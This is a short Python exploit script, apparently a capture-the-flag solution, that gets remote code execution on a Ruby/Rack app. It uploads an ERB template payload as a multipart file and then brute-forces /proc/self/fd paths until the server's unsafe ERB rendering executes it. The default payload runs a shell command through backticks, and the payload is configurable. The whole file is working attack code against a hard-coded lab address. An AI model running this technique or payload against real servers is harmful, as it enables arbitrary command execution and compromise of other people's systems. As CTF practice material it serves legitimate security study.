#!/usr/bin/env python3
"""ezERB: ERB.new(File.read(any_path)).result -> RCE via the Rack multipart tempfile.

Each request uploads a file part whose *content* is an ERB payload. Rack writes that
part to a Tempfile that stays open for the life of the request, so /proc/self/fd/<n>
points at it while the controller renders it. Scan n until one hits.
"""
import http.client, sys, uuid

HOST, PORT = "10.100.0.32", 31008
PAYLOAD = sys.argv[1] if len(sys.argv) > 1 else "<%= `/readflag 2>&1` %>"
LO, HI = (int(sys.argv[2]), int(sys.argv[3])) if len(sys.argv) > 3 else (3, 64)

def post(path, payload):
    b = "----b" + uuid.uuid4().hex
    body = (
        f"--{b}\r\nContent-Disposition: form-data; name=\"path\"\r\n\r\n{path}\r\n"
        f"--{b}\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x.erb\"\r\n"
        f"Content-Type: application/octet-stream\r\n\r\n{payload}\r\n"
        f"--{b}--\r\n"
    ).encode()
    c = http.client.HTTPConnection(HOST, PORT, timeout=15)
    c.request("POST", "/render", body,
              {"Content-Type": f"multipart/form-data; boundary={b}",
               "Content-Length": str(len(body))})
    r = c.getresponse(); d = r.read(); c.close()
    return r.status, d

for n in range(LO, HI + 1):
    try:
        st, d = post(f"/proc/self/fd/{n}", PAYLOAD)
    except Exception as e:
        print("fd %-3d err %s" % (n, e)); continue
    t = d.decode(errors="replace").strip()
    if st == 404:
        continue
    print("=== fd %d (HTTP %d) ===\n%s\n" % (n, st, t[:1500]))
